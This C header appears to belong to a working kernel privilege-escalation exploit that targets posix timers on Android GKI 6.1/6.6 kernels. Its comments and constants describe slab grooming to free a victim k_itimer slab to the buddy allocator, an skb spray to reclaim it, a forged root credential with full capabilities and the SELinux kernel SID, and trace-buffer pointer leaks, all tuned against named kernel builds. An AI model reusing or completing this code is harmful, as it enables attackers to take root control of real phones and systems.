#ifndef LSPRIVILEGE_POSIX_TIMER_INTERNAL_H
#define LSPRIVILEGE_POSIX_TIMER_INTERNAL_H

#include <stddef.h>
#include <stdatomic.h>
#include <time.h>

#include "route/posix_timer_core.h"

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
/* The stale timerqueue node must live in the first object of its slab so the
 * exec/free empties the whole page into the buddy allocator.  6.1/6.6 GKI
 * k_itimer is 0x108 bytes, giving 31 objects per order-1 slab; 2046 = 31*66
 * (the 6.6.118 port missed 3/3 plants from a misaligned index). */
#define VICTIM_IDX 2046
#define PREFILL_TIMERS 4096
/* Timers freed per plant (5 slabs of 31) before the spray is released: the
 * frees push SLUB nr_partial past min_partial so the empty victim slab is
 * discarded to the buddy allocator instead of lingering on the partial list. */
#define PREFILL_BATCH 155
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192
/* Per-thread skb writes for the reclaim burst: one uninterrupted run, no
 * inter-write sleep (the 12000x50us phased cadence panics on 6.1.145). */
#define SPRAY_WRITES 56000

/* Fake-credential geometry is profile-driven (6.1 atomic_t usage puts caps at
 * 0x28/security at 0x78; 6.6 atomic_long_t usage shifts both by 8). */
#define CRED_NODE_OFF 0x78ULL       /* timerqueue node inside k_itimer */
#define FAKE_EGID_FSUID 0xffffffff00000000ULL

#define SELINUX_SID_KERNEL 1U

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552
#define CHILD_WAKE_MAGIC 0x4b535531ULL

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048

/* Runtime device facts; the route/backend fills these from the profile. */
struct ptimer_state
{
    unsigned long long timer_site_low21;
    unsigned long long site_static;
    int setup_done;
    unsigned int timer_alloc_size;
    unsigned int cred_req_size;
    unsigned int cred_alloc_size;
    unsigned int task_alloc_size;
    unsigned long long copy_process_low21;
    unsigned long long cfg_slide;
    unsigned long long image_base;
    unsigned long long root_user_off;
    unsigned long long init_user_ns_off;
    unsigned long long init_ucounts_off;
    unsigned long long init_groups_off;
    unsigned long long fullcap;
    unsigned long long cred_uid_off;
    unsigned long long cred_caps_off;
    unsigned long long cred_security_off;
    unsigned long long cred_user_off;
    unsigned long long cred_user_ns_off;
    unsigned long long cred_ucounts_off;
    unsigned long long cred_groups_off;
    unsigned long long fake_tsec_off;
    unsigned long long selinux_blob_off;
    unsigned long long sys_exit_tp_funcs_off;
    unsigned char *raw;
    unsigned long long last_plant;
    unsigned prefill_freed;

    _Atomic int go, stop, locker_started, locker_cpu;
    _Atomic int exec_tid, target_tgid;
    void *frag_base;
    size_t frag_len;
    int ready_w, ack_r, tid_w;
    int timer_go_r, timer_go_w;
    int cpu;
    unsigned long long base;
    unsigned long long slide;
    int held;
    unsigned t_page_alloc, t_page_free;
    timer_t *prefill;

    _Atomic int burst, burst2, stop_spray;
    int pool[SPRAY_SOCKS][2];
    int pool_n;
    int rawfd[8];
    _Atomic int spray_tids[SPRAY_THREADS];
};

struct ptimer_state *ptimer_state(void);

void ptimer_slab_usage(const char *tag);
void ptimer_logf(const char *fmt, ...);
void ptimer_pin(int cpu);
unsigned ptimer_u32(const unsigned char *b, size_t o);
unsigned long long ptimer_u64(const unsigned char *b, size_t o);
void ptimer_trace_start(void);
void ptimer_trace_stop(void);
long ptimer_read_cpu(int cpu, unsigned char *buf, size_t cap);
int ptimer_is_kernel_ptr(unsigned long long v);
int ptimer_scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site);
int ptimer_scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn);
unsigned long long ptimer_plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns);
long ptimer_read_fd(int fd, unsigned char *buf, size_t cap);
int ptimer_scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn);
void ptimer_apply_config(const struct ptimer_config *config);

#endif
